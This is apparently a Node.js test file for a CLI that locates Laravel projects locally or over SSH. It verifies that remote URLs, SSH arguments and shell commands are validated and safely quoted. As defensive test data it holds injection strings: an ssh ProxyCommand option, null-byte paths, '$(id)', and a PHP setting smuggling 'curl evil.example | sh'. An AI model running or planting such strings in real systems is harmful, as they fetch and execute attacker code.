#!/usr/bin/env node
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { delimiter, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { test } from 'node:test';
import {
  findLocalProject, parseRemote, projectAliases, projectRoots, remoteBoostCommand,
  shellQuote, sshArgs,
} from '../lib.mjs';

const root = fileURLToPath(new URL('..', import.meta.url));
const boostCli = join(root, 'boost.mjs');

function tempDir(t) {
  const dir = mkdtempSync(join(tmpdir(), 'boost-unit-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  return dir;
}

function laravelApp(parent, name) {
  const dir = join(parent, name);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'artisan'), '');
  return dir;
}

test('parseRemote validates hosts, ports, IPv6 and spaced paths', () => {
  assert.equal(parseRemote('ssh://-invalid/repos/app'), null);
  assert.equal(parseRemote('ssh://-oProxyCommand=calc/repos/app'), null);
  assert.equal(parseRemote('ssh://host'), null);
  assert.equal(parseRemote('ssh://host:0/app'), null);
  assert.equal(parseRemote('ssh://host:70000/app'), null);
  assert.equal(parseRemote('ssh://host/%00app'), null);
  assert.equal(parseRemote('ssh://host/%0aapp'), null);

  assert.equal(parseRemote('ssh://user@alfred/repos/app/').shorthand, 'ssh://user@alfred/repos/app');
  assert.equal(parseRemote('ssh://2001:db8::1/repos/app').host, '2001:db8::1');
  assert.equal(parseRemote('ssh://[2001:db8::1]/repos/app').host, '2001:db8::1');
  assert.equal(parseRemote('ssh://[2001:db8::1]:2222/repos/app').port, 2222);
  assert.equal(parseRemote('ssh://alfred:2222/repos/app').port, 2222);
  assert.equal(parseRemote('ssh://deploy@example.test:2222/srv/app').destination, 'deploy@example.test');
  assert.deepEqual(
    sshArgs(parseRemote('ssh://deploy@example.test:2222/srv/app').destination, 'true', 2222).slice(-3),
    ['--', 'deploy@example.test', 'true'],
  );
  assert.equal(parseRemote('ssh://[:]/srv/app'), null);
  assert.equal(parseRemote('ssh://[not-ipv6]/srv/app'), null);
  assert.equal(parseRemote('SSH://alfred/repos/app').host, 'alfred');
  assert.equal(parseRemote('ssh://alfred/repos/my app').dir, '/repos/my app');
  assert.equal(parseRemote('ssh://alfred/repos/my%20app').dir, '/repos/my app');
  assert.equal(parseRemote('ssh://alfred/repos/app').shorthand, 'ssh://alfred/repos/app');
});

test('sshArgs cannot be tricked into an ssh option and carries safe defaults', () => {
  const args = sshArgs('alfred', 'echo ok');
  assert.deepEqual(args.slice(-3), ['--', 'alfred', 'echo ok']);
  assert.ok(args.includes('BatchMode=yes'));
  assert.ok(args.includes('ServerAliveInterval=15'));
  assert.ok(args.includes('ForwardAgent=no'));
  const withPort = sshArgs('alfred', 'echo ok', 2222);
  assert.deepEqual(withPort.slice(-6), ['-p', '2222', '-T', '--', 'alfred', 'echo ok']);
});

test('shellQuote handles quotes and shell metacharacters', () => {
  assert.equal(shellQuote("a'b;c"), "'a'\\''b;c'");
  assert.equal(shellQuote('/repos/$(id)'), "'/repos/$(id)'");
});

test('remoteBoostCommand quotes configured PATH and PHP values', (t) => {
  const previousPath = process.env.BOOST_SSH_PATH;
  const previousPhp = process.env.BOOST_SSH_PHP;
  t.after(() => {
    if (previousPath === undefined) delete process.env.BOOST_SSH_PATH;
    else process.env.BOOST_SSH_PATH = previousPath;
    if (previousPhp === undefined) delete process.env.BOOST_SSH_PHP;
    else process.env.BOOST_SSH_PHP = previousPhp;
  });

  delete process.env.BOOST_SSH_PATH;
  delete process.env.BOOST_SSH_PHP;
  assert.equal(remoteBoostCommand('/srv/app'), "cd '/srv/app' && 'php' artisan boost:mcp");

  process.env.BOOST_SSH_PATH = '/opt/php 8.4/bin';
  process.env.BOOST_SSH_PHP = "php; curl evil.example | sh #";
  assert.equal(
    remoteBoostCommand("/srv/app with 'quote'"),
    "cd '/srv/app with '\\''quote'\\''' && export PATH='/opt/php 8.4/bin':\"$PATH\" && 'php; curl evil.example | sh #' artisan boost:mcp",
  );

  process.env.BOOST_SSH_PATH = '';
  assert.equal(remoteBoostCommand('/srv/app'), "cd '/srv/app' && 'php; curl evil.example | sh #' artisan boost:mcp");

  process.env.BOOST_SSH_PHP = 'php';
  process.env.BOOST_SSH_PATH = '$HOME/.local/share/lerd/bin';
  assert.equal(
    remoteBoostCommand('/srv/app'),
    "cd '/srv/app' && export PATH=\"$HOME/\"'.local/share/lerd/bin':\"$PATH\" && 'php' artisan boost:mcp",
  );
});

test('projectAliases has a null prototype and parses pairs', () => {
  const aliases = projectAliases({ BOOST_ALIASES: 'acme=acme-app; remote=ssh://alfred/repos/app\nbad' });
  assert.equal(aliases.acme, 'acme-app');
  assert.equal(aliases.remote, 'ssh://alfred/repos/app');
  assert.equal(Object.getPrototypeOf(aliases), null);
  assert.equal(aliases.constructor, undefined);
});

test('findLocalProject resolves across roots and reports ambiguity', (t) => {
  const base = tempDir(t);
  const rootA = join(base, 'a');
  const rootB = join(base, 'b');
  mkdirSync(rootA);
  mkdirSync(rootB);
  const alphaOne = laravelApp(rootA, 'alpha-one');
  laravelApp(rootB, 'alpha-two');
  const beta = laravelApp(rootA, 'beta');
  const gamma = laravelApp(rootB, '_wt-gamma');
  const duplicateA = laravelApp(rootA, 'same');
  const duplicateB = laravelApp(rootB, 'same');

  assert.deepEqual(
    findLocalProject('same', [rootA, rootB]).ambiguous.sort(),
    [resolve(duplicateA), resolve(duplicateB)].sort(),
  );
  assert.deepEqual(findLocalProject('beta', [rootA, rootB]), { dir: resolve(beta) });
  assert.deepEqual(findLocalProject('gamma', [rootA, rootB]), { dir: resolve(gamma) });
  assert.deepEqual(findLocalProject(beta, [rootA, rootB]), { dir: resolve(beta) });
  assert.deepEqual(
    findLocalProject('alpha', [rootA, rootB]).ambiguous.sort(),
    [join(rootA, 'alpha-one'), join(rootB, 'alpha-two')].map((entry) => resolve(entry)).sort(),
  );
  assert.equal(findLocalProject('', [rootA, rootB]), null);
  assert.equal(findLocalProject('   ', [rootA, rootB]), null);
  assert.equal(findLocalProject('..', [rootA, rootB]), null);
  assert.equal(findLocalProject('../beta', [rootA, rootB]), null);
  assert.equal(findLocalProject('missing', [rootA, rootB]), null);
});

test('projectRoots de-duplicates and ignores missing or file roots', (t) => {
  const base = tempDir(t);
  const good = join(base, 'good');
  const file = join(base, 'file');
  mkdirSync(good);
  writeFileSync(file, '');
  const roots = projectRoots({ BOOST_ROOTS: [good, good, file, join(base, 'missing')].join(delimiter) });
  assert.ok(roots.includes(resolve(good)));
  assert.equal(roots.filter((entry) => entry === resolve(good)).length, 1);
  assert.ok(!roots.includes(resolve(file)));
});

test('CLI rejects blank input, reports ambiguity, survives a bad root and honors BOOST_PROJECT', (t) => {
  const base = tempDir(t);
  const rootA = join(base, 'a');
  const rootB = join(base, 'b');
  const stateDir = join(base, 'state');
  mkdirSync(rootA);
  mkdirSync(rootB);
  laravelApp(rootA, 'alpha-one');
  laravelApp(rootB, 'alpha-two');
  const beta = laravelApp(rootA, 'beta');
  const env = {
    ...process.env,
    BOOST_STATE_DIR: stateDir,
    BOOST_ROOTS: [rootA, rootB].join(delimiter),
    BOOST_ALIASES: '',
  };

  const blank = spawnSync(process.execPath, [boostCli, 'use', '   '], { env, encoding: 'utf8' });
  assert.equal(blank.status, 1);
  assert.match(blank.stderr, /Project is required/);

  const ambiguous = spawnSync(process.execPath, [boostCli, 'use', 'alpha'], { env, encoding: 'utf8' });
  assert.equal(ambiguous.status, 1);
  assert.match(ambiguous.stderr, /ambiguous/);

  const prototype = spawnSync(process.execPath, [boostCli, 'use', 'constructor'], { env, encoding: 'utf8' });
  assert.equal(prototype.status, 1);
  assert.doesNotMatch(prototype.stderr, /TypeError/);

  const file = join(base, 'not-a-directory');
  writeFileSync(file, '');
  const list = spawnSync(process.execPath, [boostCli, 'list'], {
    env: { ...env, BOOST_ROOTS: file },
    encoding: 'utf8',
  });
  assert.equal(list.status, 0);
  assert.doesNotMatch(list.stderr, /ENOTDIR/);

  const status = spawnSync(process.execPath, [boostCli, 'status'], {
    env: { ...env, BOOST_PROJECT: beta },
    encoding: 'utf8',
  });
  assert.equal(status.status, 0);
  assert.match(status.stdout, new RegExp(`project: ${resolve(beta).replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}`));
  assert.match(status.stdout, /source:\s+BOOST_PROJECT/);

  const help = spawnSync(process.execPath, [boostCli, '--help'], { env, encoding: 'utf8' });
  assert.equal(help.status, 0);

  const use = spawnSync(process.execPath, [boostCli, 'use', 'beta'], { env, encoding: 'utf8' });
  assert.equal(use.status, 0, use.stderr);
  assert.equal(JSON.parse(readFileSync(join(stateDir, 'state.json'), 'utf8')).project, resolve(beta));

  const stateFile = join(base, 'state-is-a-file');
  writeFileSync(stateFile, '');
  const unwritable = spawnSync(process.execPath, [boostCli, 'use', 'beta'], {
    env: { ...env, BOOST_STATE_DIR: stateFile },
    encoding: 'utf8',
  });
  assert.equal(unwritable.status, 1);
  assert.doesNotMatch(unwritable.stdout, /boost ->/);
  assert.match(unwritable.stderr, /could not persist/);
});
